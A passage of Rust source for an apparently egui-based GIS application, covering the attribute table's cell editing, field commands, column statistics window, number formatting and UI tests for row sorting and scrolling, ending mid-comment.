    // What the frame's commands need from the data source, read now so that none of them
    // runs while the grid's borrow (or a copy) holds the rows.
    let field_name = |i: usize| ds.fields.get(i).map(|fd| fd.name.clone());
    let statistics = statistics.and_then(|i| field_name(i).map(|name| (i, name)));
    // Only the dialog's background scan takes a copy, and only when it opens.
    let convert = convert.and_then(|(i, ty)| field_name(i).map(|name| (i, ty, name, (!streamed).then(|| ds.clone()))));
    let delete_field = delete_field.and_then(field_name);
    let time_zone = time_zone.and_then(|(i, zone)| field_name(i).map(|name| (name, zone)));
    let rename_column =
        rename_column.and_then(|i| ds.fields.get(i).map(|fd| (i, fd.name.clone(), fd.display().to_string(), ds.fields.clone())));
    // A rename kept with the column shown as it was runs nothing: no Undo step for it.
    let rename = renamed.map(|kept| {
        kept.filter(|(name, text)| {
            // Left empty, the column is shown by the field's name.
            let wanted = Some(text.trim()).filter(|t| !t.is_empty()).unwrap_or(name.as_str());
            ds.fields.iter().find(|f| f.name == *name).is_some_and(|f| f.display() != wanted)
        })
    });
    let commits: Vec<_> = commits.into_iter().map(|(fid, c, text, was)| (fid, c, text, was, ds.fields.get(c).cloned())).collect();
    // Its value refused, the editor opens again on the cell Tab left.
    let tabbed = tabbed.map(|(_, tab)| {
        ui.ctx().request_repaint();
        (tab, ds.fields.clone())
    });
    let mut refused: Option<cursor::Commit> = None;
    notify_unwritten(app, &stranded, Unwritten::NoNextCell);
    notify_unwritten(app, &replaced, Unwritten::Replaced);
    if let Some((i, name)) = statistics
        && let Some(layer) = layer_id
    {
        // By the column's place, so a second column of the same name is its own.
        let asked = json!({"layer": layer, "field": name, "index": i, "selected": selected_only});
        ask_statistics(app, asked);
    }
    // The layer or table the view shows, as the edit commands name it.
    let target = |mut p: Value| {
        match key {
            ViewKey::Layer(_) => p["layer"] = json!(layer_id),
            ViewKey::Table(id) => p["table"] = json!(id),
        }
        p
    };
    if let Some((i, ty, name, copy)) = convert {
        let params = target(json!({"field": name, "type": ty}));
        match copy {
            Some(copy) => app.table.dates = Some(dates::Dialog::new(key, table_instance, copy, i, ty, params)),
            // Use the ordinary command admission refusal before scanning a view sample.
            None => {
                let _ = app.run("edit.convertField", params);
            }
        }
    }
    if let Some((name, zone)) = time_zone {
        let _ = app.run("edit.fieldTimeZone", target(json!({"field": name, "zone": zone})));
    }
    if by_other_name {
        app.session.notify(shadowed().to_string(), true);
    }
    if let Some(rename) = rename {
        app.table.renaming = None;
        if let Some((name, text)) = rename {
            // Refused (an alias too long): said, unless the command said so.
            let mark = app.session.notice_mark();
            if let Err(e) = app.run("edit.fieldAlias", target(json!({"field": name, "alias": text})))
                && app.session.notices_since(mark).is_empty()
            {
                app.session.notify(e, true);
            }
        }
    }
    if let Some((col, name, text, schema)) = rename_column {
        drop_editing(app);
        app.table.renaming = Some(ColumnRename { view: key, table_instance, schema, col, name, text, focus: true });
    }
    if let Some(name) = delete_field {
        // Refused (a definition query reading it): said, unless the command said so.
        let mark = app.session.notice_mark();
        if let Err(e) = app.run("edit.deleteField", target(json!({"field": name})))
            && app.session.notices_since(mark).is_empty()
        {
            app.session.notify(e, true);
        }
    }
    if let Some((rows, mode, anchor)) = clicked {
        // A plain or a Ctrl/Cmd click moves the range's anchor; Shift keeps it, so a second
        // Shift-click extends from where the range started rather than from its far end.
        if let Some(a) = anchor {
            app.table.anchor = Some(a);
        }
        // A plain click in the Selected only view picks nothing: its rows are all selected.
        if !rows.is_empty() {
            match key {
                ViewKey::Layer(_) => {
                    let _ = app.run("select.rows", json!({"layer": layer_id, "rows": rows, "mode": mode}));
                }
                // A standalone table's selection is the view's own: no command, no Undo step.
                ViewKey::Table(id) => {
                    if let Some(tb) = app.session.project.table(id) {
                        app.table.select_table_rows(tb, &rows, mode);
                    }
                }
            }
        }
    }
    let ends = |editing: &Option<CellEdit>, fid: u64, c: usize| editing.as_ref().is_some_and(|e| e.fid == fid && e.col == c);
    if let Some((fid, c)) = cancel
        && ends(&app.table.editing, fid, c)
    {
        app.table.editing = None;
    }
    for (fid, c, text, was, field) in commits {
        if ends(&app.table.editing, fid, c) {
            app.table.editing = None;
        }
        // Its feature where it is now, in the layer or table as it is (the table's own Delete
        // runs after `ds` was read); gone, nothing is written.
        let rows = match key {
            ViewKey::Layer(_) => layer_id.and_then(|id| app.session.map().layer(id)).map(|l| &l.dataset.features),
            ViewKey::Table(id) => app.session.project.table(id).map(|t| &t.dataset.features),
        };
        let live = rows.and_then(|rows| rows.rows().position(|f| f.id() == fid));
        let (Some(fd), Some(r)) = (field, live) else { continue };
        // Left as it was opened, nothing is written. Typed in, it is compared with the value
        // stored now; while an edit of the table is still to land, that one may change yet, so
        // it goes on to be refused below, and said.
        let unchanged = match &was {
            Some(was) => text == *was,
            None => {
                let stored = rows.and_then(|rows| rows.row(r)).map(|row| cursor::edit_text(row.value(c)));
                stored.as_deref() == Some(text.as_str()) && !matches!(key, ViewKey::Table(id) if rows_moving(app, id).is_some())
            }
        };
        if unchanged {
            continue;
        }
        // Text that isn't a value of the field (a number mistyped) is refused, not
        // written as null or false.
        if !fits(&text, fd.ty) {
            let msg = refusal(&text, &fd);
            app.session.notify(msg, true);
            refused = Some((fid, c, text, was));
            continue;
        }
        // A standalone table's value goes by row number: while an edit of the table is still
        // to land (a Delete), the number would name another record once it has. Said, and
        // nothing is written.
        if let ViewKey::Table(id) = key
            && rows_moving(app, id).is_some()
        {
            let msg = crate::i18n::fmt(
                "“{text}” wasn't written to {field}: the table's last edit is still being made. Type it again once it has finished.",
                &[("text", text.trim()), ("field", &fd.name)],
            );
            app.session.notify(msg, true);
            refused = Some((fid, c, text, was));
            continue;
        }
        // Refused (editing turned off, a domain or rule): said, unless the command said so.
        let mark = app.session.notice_mark();
        if let Err(e) = app.run("edit.setValue", target(json!({"row": r, "field": fd.name, "value": text}))) {
            if app.session.notices_since(mark).is_empty() {
                app.session.notify(e, true);
            }
            refused = Some((fid, c, text, was));
        }
    }
    if let Some((tab, schema)) = tabbed {
        match refused.filter(|r| r.0 == tab.fid && r.1 == tab.col) {
            // It stays on the cell with what was typed; Escape leaves it.
            Some((fid, col, text, was)) => {
                let mut again = CellEdit::new(key, fid, col, text, &schema, table_instance);
                match was {
                    Some(was) => again.was = was,
                    None => again.touched = true,
                }
                // What was typed after the Tab is this box's, the caret where it was.
                let id = egui::Id::unique(("table_cell", key, fid, col));
                let selected = egui::text_edit::TextEditState::load(ui.ctx(), id).and_then(|state| state.cursor.char_range());
                (again.early, again.typed) = (Some(Early::Kept(selected)), tab.typed);
                app.table.editing = Some(again);
            }
            None => app.table.tab = Some(tab),
        }
    }
    // Last, so a cell being typed in is kept before the menu's rows act.
    if let Some(at) = menu_row {
        rowmenu::show(app, key, at);
    }
    // A sort on the frame that failed is said on the next one, at once; one running off it (started
    // this frame or before, or finished and waiting for a gesture to end) is looked at again.
    // Not `sorting`: a job finished since `land` looked has yet to be shown.
    if let Some(order) = app.table.row_order.as_ref() {
        if order.failed.is_some() {
            ui.ctx().request_repaint();
        }
        #[cfg(not(target_arch = "wasm32"))]
        if order.pending.is_some() {
            ui.ctx().request_repaint_after(std::time::Duration::from_millis(50));
        }
    }
}

/// The window with a column's statistics, until it is closed.
fn statistics_window(app: &mut RustGisApp, ctx: &egui::Context) {
    let Some(st) = app.table.stats.as_mut() else { return };
    let forward = std::mem::take(&mut st.forward);
    let (title, covers, lines) = (stats_title(&st.answer), stats_coverage(&st.answer), stats_lines(&st.answer));
    let mut open = true;
    let shown = egui::Window::new(tl!("Column Statistics"))
        .id(egui::Id::unique("column_statistics"))
        .open(&mut open)
        .collapsible(false)
        .resizable(false)
        .pivot(egui::Align2::CENTER_CENTER)
        .default_pos(ctx.content_rect().center() + vec2(0.0, -40.0))
        .show(ctx, |ui| {
            ui.label(egui::RichText::new(title).strong());
            ui.label(egui::RichText::new(covers).weak());
            ui.add_space(4.0);
            egui::Grid::new("column_statistics_grid").num_columns(2).spacing([16.0, 4.0]).show(ui, |ui| {
                for (name, value, _) in &lines {
                    ui.label(name);
                    ui.label(egui::RichText::new(value).monospace());
                    ui.end_row();
                }
            });
            ui.add_space(4.0);
            if ui.button(tl!("Copy")).clicked() {
                // The values as the answer holds them, not as the window rounds them, for a spreadsheet.
                let numeric = st.answer.get("kind").and_then(Value::as_str) == Some("number");
                ui.ctx().copy_text(stats_tsv(&lines, numeric));
            }
        });
    if let Some(shown) = shown.filter(|_| forward) {
        ctx.move_to_top(shown.response.layer_id);
    }
    if !open {
        app.table.stats = None;
    }
}

/// The statistics as tab-separated lines, one per statistic: a tab or line break inside a name
/// or value (a text column's minimum, say) becomes a space so it can't split the pasted table,
/// and formula-like text values get CSV export's leading apostrophe guard while numeric columns'
/// computed numbers stay unguarded.
fn stats_tsv(lines: &[(String, String, String)], numeric: bool) -> String {
    let cell = |s: &str, guard: bool| {
        let clean = s.replace(['\t', '\r', '\n'], " ");
        if guard && rustgis_engine::data::io::csv_needs_guard(s) { format!("'{clean}") } else { clean }
    };
    let text: Vec<String> = lines.iter().map(|(n, _, full)| format!("{}\t{}", cell(n, true), cell(full, !numeric))).collect();
    text.join("\n")
}

/// The window's first line: the layer and the field.
fn stats_title(answer: &Value) -> String {
    let text = |k: &str| answer.get(k).and_then(Value::as_str).unwrap_or_default().to_string();
    crate::i18n::fmt("{layer} › {field}", &[("layer", &text("layer")), ("field", &text("field"))])
}

/// Which rows the statistics cover: all of them, or the selected ones, and how many of those the
/// layer's definition query left out (the table itself lists them all).
fn stats_coverage(answer: &Value) -> String {
    let n = answer.get("rows").and_then(Value::as_u64).unwrap_or(0);
    let selected = answer.get("selected").and_then(Value::as_bool).unwrap_or(false);
    let hidden = answer.get("hiddenByQuery").and_then(Value::as_u64).unwrap_or(0);
    let count = fmt_stat(n as f64);
    let left_out = fmt_stat(hidden as f64);
    let args = [("n", count.as_str()), ("hidden", left_out.as_str())];
    if hidden > 0 {
        return if selected {
            crate::i18n::fmt("{n} selected row(s) counted; {hidden} hidden by the definition query", &args)
        } else {
            crate::i18n::fmt("{n} row(s) counted; {hidden} hidden by the definition query", &args)
        };
    }
    match (selected, n) {
        (true, 1) => crate::i18n::fmt("The 1 selected row", &args),
        (true, _) => crate::i18n::fmt("The {n} selected rows", &args),
        (false, 1) => crate::i18n::fmt("All 1 row", &args),
        (false, _) => crate::i18n::fmt("All {n} rows", &args),
    }
}

/// The rows of the statistics window: each statistic's name, its value as the window shows it, and
/// its value as the answer holds it, in full, for the copy. The field's kind decides the rows (a
/// text or date field has no sum or mean); the values left out, when there are any, last.
fn stats_lines(answer: &Value) -> Vec<(String, String, String)> {
    let number = answer.get("kind").and_then(Value::as_str) == Some("number");
    let count = |k: &str| fmt_stat(answer.get(k).and_then(Value::as_f64).unwrap_or(0.0));
    let value = |k: &str| match answer.get(k) {
        // A whole number past 2^53 is an integer (or its digits), shown as it is, never as a decimal.
        Some(Value::Number(n)) if !n.is_f64() => n.to_string().parse::<i128>().map(fmt_whole).unwrap_or_else(|_| n.to_string()),
        Some(Value::Number(n)) => match n.as_f64() {
            // A whole number a decimal holds is grouped as a whole, not in scientific form from 1e15.
            Some(x) if number && x.fract() == 0.0 && x.abs() < 9_007_199_254_740_992.0 => fmt_whole(x as i128),
            x => x.map(fmt_stat).unwrap_or_default(),
        },
        Some(Value::String(s)) if number => s.parse::<i128>().map(fmt_whole).unwrap_or_else(|_| s.clone()),
        Some(Value::String(s)) => s.clone(),
        _ => tl!("none").to_string(),
    };
    // The same value as the answer holds it: a number's digits as they are, text as it is.
    let full = |k: &str| match answer.get(k) {
        Some(Value::Number(n)) => n.to_string(),
        Some(Value::String(s)) => s.clone(),
        _ => String::new(),
    };
    let line = |name: &str, shown: String, exact: String| (name.to_string(), shown, exact);
    let mut out = vec![line(tl!("Count"), count("count"), full("count")), line(tl!("Empty"), count("nulls"), full("nulls"))];
    if number {
        out.push(line(tl!("Sum"), value("sum"), full("sum")));
        out.push(line(tl!("Mean"), value("mean"), full("mean")));
        out.push(line(tl!("Minimum"), value("min"), full("min")));
        out.push(line(tl!("Maximum"), value("max"), full("max")));
        out.push(line(tl!("Standard deviation"), value("stdDev"), full("stdDev")));
        if answer.get("skipped").and_then(Value::as_u64).unwrap_or(0) > 0 {
            out.push(line(tl!("Not numbers"), count("skipped"), full("skipped")));
        }
    } else {
        // The copy keeps "more than" for a capped count, with the digits plain.
        let capped = answer.get("distinctCapped").and_then(Value::as_bool).unwrap_or(false);
        let more = |v: String| if capped { crate::i18n::fmt("more than {n}", &[("n", &v)]) } else { v };
        out.push(line(tl!("Distinct"), more(count("distinct")), more(full("distinct"))));
        out.push(line(tl!("Minimum"), value("min"), full("min")));
        out.push(line(tl!("Maximum"), value("max"), full("max")));
    }
    out
}

/// A whole number with all its digits, grouped by thousands.
fn fmt_whole(v: i128) -> String {
    let digits = v.unsigned_abs().to_string();
    let mut out = String::new();
    for (i, c) in digits.chars().enumerate() {
        if i > 0 && (digits.len() - i).is_multiple_of(3) {
            out.push(',');
        }
        out.push(c);
    }
    if v < 0 { format!("-{out}") } else { out }
}

/// A number for reading: digits grouped by thousands, a fraction to the precision its size
/// deserves (6 places below 1, 4 below 1,000, else 2) without trailing zeros, and very large or
/// small ones in scientific form.
fn fmt_stat(x: f64) -> String {
    if !x.is_finite() {
        return x.to_string();
    }
    let a = x.abs();
    if a != 0.0 && !(1e-6..1e15).contains(&a) {
        return format!("{x:e}");
    }
    let places = if x.fract() == 0.0 {
        0
    } else if a >= 1000.0 {
        2
    } else if a >= 1.0 {
        4
    } else {
        6
    };
    let text = format!("{a:.places$}");
    let (whole, fraction) = text.split_once('.').unwrap_or((text.as_str(), ""));
    let fraction = fraction.trim_end_matches('0');
    let mut out = String::new();
    for (i, c) in whole.chars().enumerate() {
        if i > 0 && (whole.len() - i) % 3 == 0 {
            out.push(',');
        }
        out.push(c);
    }
    if !fraction.is_empty() {
        out.push('.');
        out.push_str(fraction);
    }
    // A value that rounds to nothing is no minus zero.
    if x < 0.0 && out.chars().any(|c| c.is_ascii_digit() && c != '0') { format!("-{out}") } else { out }
}

/// Whether `text` reads as a value of a `ty` field (`Value::parse`'s reading): blank is null;
/// a number that doesn't parse (or isn't finite, or for a whole number is out of range), or a
/// word that isn't yes or no, isn't.
fn fits(text: &str, ty: rustgis_engine::data::FieldType) -> bool {
    use rustgis_engine::data::FieldType as T;
    let t = text.trim();
    t.is_empty()
        || t.eq_ignore_ascii_case("<null>")
        || match ty {
            T::Text => true,
            // A whole number, also written as a float (`1e3`), in range (`Value::parse` would
            // truncate a fraction or saturate past the range).
            T::Integer => {
                t.parse::<i64>().is_ok() || t.parse::<f64>().is_ok_and(|f| f.fract() == 0.0 && f >= i64::MIN as f64 && f < i64::MAX as f64)
            }
            T::Double => t.parse::<f64>().is_ok_and(f64::is_finite),
            T::Boolean => rustgis_engine::data::Value::yes_no(t).is_some(),
            // ISO 8601: `2026-03-05`; for a date-time, that and `14:30`, with or without a zone.
            T::Date => rustgis_engine::data::Date::parse(t).is_some(),
            T::DateTime => rustgis_engine::data::DateTime::parse(t).is_some(),
        }
}

/// Why `text` isn't kept in `field`, which it doesn't fit: for a date, how to write one, since
/// `3/6/2026` can be either of two days.
fn refusal(text: &str, field: &rustgis_engine::data::Field) -> String {
    use rustgis_engine::data::FieldType as T;
    let (text, name) = (text.trim(), field.name.as_str());
    match field.ty {
        T::Date => crate::i18n::fmt(
            "“{text}” isn't a date: write it as YYYY-MM-DD. {field} is left as it was.",
            &[("text", text), ("field", name)],
        ),
        T::DateTime => crate::i18n::fmt(
            "“{text}” isn't a date and time: write it as YYYY-MM-DD HH:MM. {field} is left as it was.",
            &[("text", text), ("field", name)],
        ),
        ty => crate::i18n::fmt(
            "“{text}” isn't a {type} value: {field} is left as it was.",
            &[("text", text), ("type", tl_raw!(ty.label())), ("field", name)],
        ),
    }
}

#[cfg(test)]
mod count_tests;

#[cfg(test)]
mod scroll_tests;
#[cfg(test)]
mod sort_tests;

#[cfg(test)]
mod tab_tests;

#[cfg(test)]
mod width_tests;

#[cfg(all(test, not(target_arch = "wasm32")))]
mod window_tests;

#[cfg(test)]
mod tests {
    use super::*;
    use egui_kittest::kittest::Queryable;
    use rustgis_engine::data::Value as V;

    /// The docked table keeps its row order across frames, then refreshes when a view option
    /// changes or an edit reaches the dataset through the session.
    #[test]
    fn table_reuses_row_order_until_inputs_change() {
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let mut ds = Dataset::new("Parcels", rustgis_engine::data::GeometryType::Point, fields(&["Name"]));
        for name in ["Bravo parcel", "Alpha parcel", "Other lot"] {
            ds.push(None, vec![V::Text(name.into())]);
        }
        let id = app.session.map_mut().add_dataset(ds);
        app.session.table_layer = Some(id);
        app.session.run("edit.enable", &json!({"on": true})).unwrap();
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1400.0, 1000.0)).build_ui_state(
            |ui, app: &mut RustGisApp| {
                app.logic(&ui.ctx().clone());
                show(app, ui);
            },
            app,
        );
        h.run_steps(2);
        h.get_by_label("Name").click();
        h.run_steps(4);
        let indices: fn(&RustGisApp) -> &[usize] = |app| app.table.row_order.as_ref().unwrap().indices.as_slice();
        assert_eq!(indices(h.state()), [1, 0, 2]);
        let before = indices(h.state()).as_ptr();
        h.run_steps(3);
        assert_eq!(indices(h.state()).as_ptr(), before, "unchanged frames reuse the sorted indices");

        h.state_mut().table.seed_filter_for_tests(" PARCEL ");
        h.run_steps(2);
        assert_eq!(indices(h.state()), [1, 0]);
        assert!(h.query_by_label("Other lot").is_none());

        h.get_by_label("Selected only").click();
        h.state_mut().session.run("select.rows", &json!({"layer": id, "rows": [0, 1], "mode": "new"})).unwrap();
        h.run_steps(3);
        assert_eq!(indices(h.state()), [1, 0]);
        h.state_mut().session.run("select.rows", &json!({"layer": id, "rows": [1, 2], "mode": "new"})).unwrap();
        h.run_steps(2);
        assert_eq!(indices(h.state()), [1]);
        assert!(h.query_by_label("Bravo parcel").is_none());

        h.state_mut().session.run("edit.setValue", &json!({"layer": id, "row": 2, "field": "Name", "value": "Aardvark parcel"})).unwrap();
        h.run_steps(2);
        assert_eq!(indices(h.state()), [2, 1]);
        assert!(h.query_by_label("Aardvark parcel").is_some());
    }

    /// A table opened for another layer starts at its first row and column, and one gone back to is
    /// where it was left (#5545). A new project's table with the id of the last one's starts afresh.
    #[test]
    fn each_table_has_its_own_scroll_position() {
        use egui_kittest::kittest::NodeT;
        let columns = ["a", "b", "c", "d", "e", "f", "g", "h", "i", "j", "k", "l"];
        let dataset = |name: &str| {
            let mut ds = Dataset::new(name, rustgis_engine::data::GeometryType::None, fields(&columns));
            for row in 0..200 {
                ds.push(None, columns.iter().map(|c| V::Text(format!("{name} {c} {row}"))).collect());
            }
            ds
        };
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        let [cities, countries] = ["Cities", "Countries"].map(|name| app.session.map_mut().add_dataset(dataset(name)));
        app.session.table_layer = Some(cities);
        let mut h = egui_kittest::Harness::builder().with_size(vec2(1000.0, 800.0)).build_ui_state(
            |ui, app: &mut RustGisApp| {
                app.logic(&ui.ctx().clone());
                show(app, ui);
            },
            app,
        );
        h.run_steps(3);
        let first = h.get_by_label("Cities a 0").rect().min;
        let scrolled = |h: &mut egui_kittest::Harness<'_, RustGisApp>| {
            h.hover_at(first + vec2(200.0, 40.0));
            h.event(egui::Event::MouseWheel {
                unit: egui::MouseWheelUnit::Point,
                delta: vec2(-300.0, -1000.0),
                modifiers: egui::Modifiers::NONE,
                phase: egui::TouchPhase::Move,
                source: egui::MouseWheelSource::Wheel,
            });
            h.run_steps(10);
        };
        // The cells on screen and where they are, which both scroll offsets decide.
        let cells = |h: &egui_kittest::Harness<'_, RustGisApp>, name: &str| -> Vec<_> {
            h.get_all_by_label_contains(&format!("{name} ")).map(|cell| (cell.accesskit_node().label(), cell.rect().min)).collect()
        };
        let x = |h: &egui_kittest::Harness<'_, RustGisApp>| h.get_by_label("f").rect().min.x;
        let unscrolled = x(&h);
        scrolled(&mut h);
        assert!(h.query_by_label("Cities a 0").is_none(), "scrolled down");
        assert!(x(&h) < unscrolled, "scrolled sideways");
        let left = cells(&h, "Cities");
        let open = |h: &mut egui_kittest::Harness<'_, RustGisApp>, layer: u32| {
            h.state_mut().run("table.open", json!({"layer": layer})).unwrap();
            h.run_steps(3);
        };
        open(&mut h, countries);
        assert_eq!(h.query_by_label("Countries a 0").map(|cell| cell.rect().min), Some(first), "its first row and column");
        open(&mut h, cities);
        assert_eq!(cells(&h, "Cities"), left, "where it was left");

        let mut first_cell = None;
        for name in ["Old", "New"] {
            h.state_mut().run("project.new", json!({})).unwrap();
            let id = h.state_mut().session.project.add_table(dataset(name));
            h.state_mut().session.table_standalone = Some(id);
            h.run_steps(3);
            assert_eq!(id, 1, "ids start again");
            let cell = h.get_by_label(&format!("{name} a 0")).rect().min;
            assert_eq!(cell, *first_cell.get_or_insert(cell), "{name}: its first row and column");
            scrolled(&mut h);
            assert!(h.query_by_label(&format!("{name} a 0")).is_none(), "{name}: scrolled down");
        }
    }

    /// The values of a one-column table in the order the table lists them.
    fn row_order(values: &[V], ascending: bool, filter: &str, selection: Option<&[usize]>) -> Vec<String> {
        let mut ds = Dataset::new("Values", rustgis_engine::data::GeometryType::Point, fields(&["v"]));
        for v in values {
            ds.push(None, vec![v.clone()]);
        }
        let mut cache = None;
        let rows = RowOrder::displayed(&mut cache, &ds, &[(0, ascending)], filter, selection).unwrap();
        rows.iter().map(|&r| format!("{:?}", ds.value(r, 0))).collect()
    }

    /// Values as their debug text, so that NaN, which doesn't equal itself, can be compared.
    fn shown(values: &[V]) -> Vec<String> {
        values.iter().map(|v| format!("{v:?}")).collect()
    }

    #[test]
    fn row_order_puts_negative_infinity_first() {
        let values = [-4.5, 3.5, -0.5, 10.5, 7.5, f64::NEG_INFINITY].map(V::Float);
        let mut want = shown(&[f64::NEG_INFINITY, -4.5, -0.5, 3.5, 7.5, 10.5].map(V::Float));
        assert_eq!(row_order(&values, true, "", None), want);
        want.reverse();
        assert_eq!(row_order(&values, false, "", None), want);
    }

    #[test]
    fn row_order_puts_infinity_and_nan_after_the_numbers() {
        let values = [V::Float(f64::NAN), V::Float(f64::INFINITY), V::Float(20.0), V::Null, V::Float(-3.0)];
        let want = shown(&[V::Null, V::Float(-3.0), V::Float(20.0), V::Float(f64::INFINITY), V::Float(f64::NAN)]);
        assert_eq!(row_order(&values, true, "", None), want);
    }

    /// The same order however the rows came, whatever mix of kinds the column holds.
    #[test]
    fn row_order_of_mixed_kinds_does_not_depend_on_how_the_rows_came() {
        let date = rustgis_engine::data::Date::parse("2026-12-01").unwrap();
        let want = [
            V::Null,
            V::Bool(true),
            V::Int(9),
            V::Float(9.5),
            V::Date(date),
            V::Text("10".into()),
            V::Text("A".into()),
            V::Text("a".into()),
        ];
        let expected = shown(&want);
        // Every permutation, by Heap's algorithm.
        let mut values = want.to_vec();
        let mut counts = vec![0; values.len()];
        let mut i = 1;
        assert_eq!(row_order(&values, true, "", None), expected);
        while i < values.len() {
            if counts[i] < i {
                values.swap(if i % 2 == 0 { 0 } else { counts[i] }, i);
                assert_eq!(row_order(&values, true, "", None), expected, "rows {values:?}");
                counts[i] += 1;
                i = 1;
            } else {
                counts[i] = 0;
                i += 1;
            }
        }
        let reversed: Vec<_> = expected.iter().rev().cloned().collect();
        assert_eq!(row_order(&values, false, "", None), reversed);
    }

    /// Whether a sort was started off the frame and not yet taken, finished or not.
    #[cfg(not(target_arch = "wasm32"))]
    fn started(cache: &Option<RowOrder>) -> bool {
        cache.as_ref().is_some_and(|order| order.pending.is_some())
    }

    /// Waits for the sort running off the frame to finish, without taking it.
    #[cfg(not(target_arch = "wasm32"))]
    fn sort_finishes(cache: &Option<RowOrder>) {
        let deadline = web_time::Instant::now() + std::time::Duration::from_secs(60);
        while RowOrder::sorting(cache) {
            assert!(web_time::Instant::now() < deadline, "the sort never finished");
            std::thread::yield_now();
        }
    }

    /// Waits for the sort running off the frame by `sort` to land, taking it as a frame would.
    #[cfg(not(target_arch = "wasm32"))]
    fn sort_lands(cache: &mut Option<RowOrder>, ds: &Dataset, sort: &[(usize, bool)]) {
        sort_finishes(cache);
        let mut asked = sort.to_vec();
        assert!(RowOrder::land(cache, ds, &mut asked).is_none(), "the sort failed");
        assert_eq!(asked, sort);
        assert!(!started(cache), "the sort landed");
    }

    /// A sort of more rows than a frame sorts runs off it: the rows show in the order they were
    /// until it lands, then in the order the frame would have sorted them. Cancel leaves them, and
    /// the column headers, in the order shown.
    #[cfg(not(target_arch = "wasm32"))]
    #[test]
    fn a_long_sort_runs_off_the_frame_showing_the_rows_as_they_were() {
        let n = SORT_ON_FRAME + 1;
        let mut ds = Dataset::new("Values", rustgis_engine::data::GeometryType::Point, fields(&["v", "w"]));
        for i in 0..n {
            // Repeats, both cases and a letter that isn't ASCII, so the order has ties to keep.
            let v = match i % 4 {
                0 => V::Text(format!("Lot {}", (n - i) % 997)),
                1 => V::Text(format!("lot {}", i % 991)),
                2 => V::Text(format!("Łot {}", i % 13)),
                _ => V::Int((i % 89) as i64),
            };
            ds.push(None, vec![v, V::Int((i % 7) as i64)]);
        }
        let sorted = |sort: &[(usize, bool)]| {
            let mut rows: Vec<usize> = (0..n).collect();
            sort_on_frame(&ds, &mut rows, sort).unwrap();
            rows
        };
        let mut cache = None;
        let shown = RowOrder::displayed(&mut cache, &ds, &[(0, true)], "", None).map(<[usize]>::to_vec);
        assert_eq!(shown, Some((0..n).collect()), "as they come until the sort lands");
        assert!(started(&cache));
        sort_lands(&mut cache, &ds, &[(0, true)]);
        let up = sorted(&[(0, true)]);
        assert_eq!(RowOrder::displayed(&mut cache, &ds, &[(0, true)], "", None), Some(up.as_slice()));
        // Turned round: ascending until the descending order lands.
        assert_eq!(RowOrder::displayed(&mut cache, &ds, &[(0, false)], "", None), Some(up.as_slice()));
        sort_lands(&mut cache, &ds, &[(0, false)]);
        assert_eq!(RowOrder::displayed(&mut cache, &ds, &[(0, false)], "", None).map(<[usize]>::to_vec), Some(sorted(&[(0, false)])));
        // By a second column within the first.
        let by_two = [(1, false), (0, true)];
        RowOrder::displayed(&mut cache, &ds, &by_two, "", None);
        sort_lands(&mut cache, &ds, &by_two);
        assert_eq!(RowOrder::displayed(&mut cache, &ds, &by_two, "", None).map(<[usize]>::to_vec), Some(sorted(&by_two)));

        // Cancel: the rows stay as shown, ascending, and so does the sort the headers say.
        let mut app = RustGisApp::new(rustgis_engine::Session::new(rustgis_engine::Project::default()));
        RowOrder::displayed(&mut app.table.row_order, &ds, &[(0, true)], "", None);
        sort_lands(&mut app.table.row_order, &ds, &[(0, true)]);
        app.table.sort = vec![(0, false)];
        RowOrder::displayed(&mut app.table.row_order, &ds, &[(0, false)], "", None);
        assert!(started(&app.table.row_order));
        cancel_sort(&mut app);
        assert!(!started(&app.table.row_order));
        assert_eq!(app.table.sort, vec![(0, true)]);
        let sort = app.table.sort.clone();
        assert_eq!(RowOrder::displayed(&mut app.table.row_order, &ds, &sort, "", None), Some(up.as_slice()));
        assert!(!started(&app.table.row_order), "the order shown is the sort's: nothing to sort again");

        // A sort finished after another was asked for doesn't land: the rows stay as shown until
        // the one asked for does.
        let mut cache = None;
        RowOrder::displayed(&mut cache, &ds, &[(0, true)], "", None);
        sort_lands(&mut cache, &ds, &[(0, true)]);
        RowOrder::displayed(&mut cache, &ds, &[(0, false)], "", None);
        sort_finishes(&cache);
        let mut asked = vec![(1, true)];
        assert!(RowOrder::land(&mut cache, &ds, &mut asked).is_none());
        assert_eq!(asked, vec![(1, true)]);
        assert!(started(&cache), "left for the sort asked for to replace");
        assert_eq!(RowOrder::displayed(&mut cache, &ds, &[(1, true)], "", None), Some(up.as_slice()));
        sort_lands(&mut cache, &ds, &[(1, true)]);

        // A sort that fails leaves the rows as shown, and the headers say their order.
        RowOrder::displayed(&mut cache, &ds, &[(0, true)], "", None);
        sort_lands(&mut cache, &ds, &[(0, true)]);
        RowOrder::displayed(&mut cache, &ds, &[(0, false)], "", None);
        if let Some(job) = cache.as_mut().and_then(|order| order.pending.as_mut()) {
            job.slot = crate::Slot::default();
            *job.slot.lock().unwrap() = Some(Err(SortStopped::Failed("refused".into())));
        }
        let mut asked = vec![(0, false)];
        assert_eq!(RowOrder::land(&mut cache, &ds, &mut asked).as_deref(), Some("refused"));
        assert_eq!(asked, vec![(0, true)]);
        assert_eq!(RowOrder::displayed(&mut cache, &ds, &asked, "", None), Some(up.as_slice()));
        assert!(!started(&cache), "the order shown is the headers': nothing to sort again");

        // Rows kept from before an edit are in no order the headers can say: Cancel shows them as
        // they come, unsorted.
        let mut edited = ds.clone();
        edited.features.set_value(0, 1, V::Int(-1));
        RowOrder::displayed(&mut app.table.row_order, &edited, &[(0, true)], "", None);
        app.table.sort = vec![(0, true)];
        assert!(started(&app.table.row_order));
        cancel_sort(&mut app);
        assert!(app.table.sort.is_empty());
        assert_eq!(RowOrder::displayed(&mut app.table.row_order, &edited, &[], "", None), None);
    }

    #[test]
    fn row_order_sorts_only_the_rows_a_filter_or_the_selection_keeps() {
        let values = [-4.5, 3.5, -0.5, f64::NEG_INFINITY].map(V::Float);
        assert_eq!(row_order(&values, true, ".5", None), shown(&[-4.5, -0.5, 3.5].map(V::Float)));
        assert_eq!(row_order(&values, true, "", Some(&[2, 3])), shown(&[f64::NEG_INFINITY, -0.5].map(V::Float)));
        assert_eq!(row_order(&values[..1], true, "", None), shown(&values[..1]));
        assert!(row_order(&[], true, "", None).is_empty());
    }

    /// A value typed into a cell is kept on Enter, and Escape leaves the cell as it was (not the
    /// tool: the shortcuts run first, egui has dropped the focus on Escape by then). The editor
